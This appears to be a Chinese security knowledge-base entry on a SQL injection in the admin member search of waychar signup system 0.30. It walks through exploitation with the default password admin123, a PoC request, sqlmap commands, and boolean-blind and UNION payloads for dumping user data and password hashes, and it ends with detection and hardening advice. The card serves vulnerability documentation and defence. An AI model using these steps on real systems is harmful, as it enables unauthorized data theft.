---
id: web-generic-sqli-waychar-admin-user-list-mobi-union
title: waychar 报名系统 0.30 后台会员列表 mobi 注入：管理员会话下两列 UNION 注出数据
type: scenario
domain: web
path: web/generic/sqli
technique: waychar-admin-user-list-mobi-union
tags:
- php
- sqli
- mysql
- cms
- signup-system
- sqlmap
- union
- admin-panel
affected_versions: VER 0.30
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V954
  verified_at: '2026-11-18T05:45:47+08:00'
  notes: 已对照原文与图16-20核对：图20确认list action的admin_check、['mobi']→拼入select id,mobi from w_user where is_del=0 ... order by id desc limit 0,100；图17确认POST c=user&action=list与admin_check=ok会话；图18/19确认sqlmap布尔/时间盲注与2列UNION；图16确认会员管理搜索界面；默认密码admin123与原文一致（原文未给截图）。affected_versions『VER 0.30』与标题及图01一致。未验证点：未本地复现；UNION结果在页面渲染为代码推断。
url: /docs/web/generic/sqli/web-generic-sqli-waychar-admin-user-list-mobi-union/
draft: false
kb_aliases:
- waychar 后台 SQL注入
- controller/user.php mobi 注入
- 会员管理搜索注入
- 报名系统后台注入
---

## 一句话结论

waychar 报名系统 0.30 后台会员管理列表的 `controller/user.php` 把 `$_POST['mobi']` 不做过滤拼进 `$where`，再拼入 `select id,mobi from w_user ... $where ...`；登录后台后（默认管理员密码 admin123）只需在搜索框提交手机号并抓包，即可用 sqlmap 做布尔/时间盲注或以两列 UNION 查询提取数据库内容。

## 原理

- `controller/user.php` 的 `list` action（约 12–24 行）先执行 `admin_check()`，然后 `$mobi = get($_POST['mobi'])`；非空时 `$where = " and mobi = '$mobi'"`。
- 最终 SQL 为 `select id,mobi from w_user where is_del = 0 $where order by id desc limit 0,100`，`mobi` 单引号可闭合，且 `$where` 在拼接时没有参数化。
- 后台入口需要管理员会话，但产品默认管理员密码为 admin123，默认口令 + 后台注入组合后仍然容易利用。
- sqlmap 对 `mobi` 确认了布尔盲注、时间盲注与 UNION 查询（查询为 2 列：`id,mobi`），UNION 结果会直接渲染在会员列表页。
- 与前台 `controller/ajax.php` 多处注入同源：`get()` 不做过滤、字符串直接拼接，说明该产品整体缺少参数化。

## 触发条件

- 目标运行 waychar 报名系统 VER 0.30，后台可访问。
- 拥有一个后台管理员会话（默认口令 admin123，或通过弱口令/其他漏洞获得）。
- `controller/user.php` 的 `list` action 未对 `mobi` 做类型/字符白名单校验。

## 利用步骤

1. 访问后台并登录（默认账号口令常见为 admin/admin123），进入“会员管理”。
2. 在“请输入用户的手机号码”搜索框输入任意号码（如 `13711112222`），抓取 `POST /index.php?c=user&action=list` 请求，保存为文本。
3. 用 sqlmap 加载请求文件：`python3 sqlmap.py -r search.txt`（或直接 `-p mobi`），确认布尔/时间盲注与后端 MySQL 版本。
4. 需要回显时用 UNION：查询为 2 列，构造 `mobi=13711112222' UNION ALL SELECT CONCAT(0x716e707871,0x726d5...),2-- -`（按 sqlmap 生成的具体 payload），结果出现在会员列表字段中。
5. 继续用 sqlmap 导出 `w_user` 等表数据（手机号、密码哈希等），评估能否进一步重置口令。

## PoC

```text
POST /index.php?c=user&action=list HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<admin session>; admin_check=ok

mobi=13711112222

# sqlmap
python3 sqlmap.py -r search.txt -p mobi --batch
# 布尔盲注示例：mobi=13711112222' AND 3630=3630 AND 'tdpE'='tdpE
# 两列 UNION：mobi=13711112222' UNION ALL SELECT CONCAT(0x716e707871,0x726d5...),2-- -
```

## 变体与关联

- 前台 `controller/ajax.php` 的登录/找回密码/活动详情/改密多处注入见 `web-generic-sqli-waychar-ajax-controller-multi-action-concat`。
- 与“SeaCMS 后台 members 多参数注入”等后台多参数拼接卡同类，均为后台功能参数未过滤直接拼 SQL。
- 默认口令 admin123 属于产品默认配置问题；若目标修改了口令，需要先通过弱口令或其他方式获得后台会话，再使用本注入点。

## 检测与防御

- 后台所有查询参数化，`$where` 拼接改为预处理占位符；`mobi` 用手机号正则白名单校验。
- 修改默认管理员口令并强制复杂度；后台登录加验证码/限速/多因素认证。
- 数据库最小权限、关闭详细报错；审计 `c=user&action=list` 中 `mobi` 含引号/UNION/SLEEP 的请求。
- 检测：Web 日志与 WAF 关注 `action=list` 的异常 `mobi`；会员列表返回内容异常变化时排查 UNION 注入。
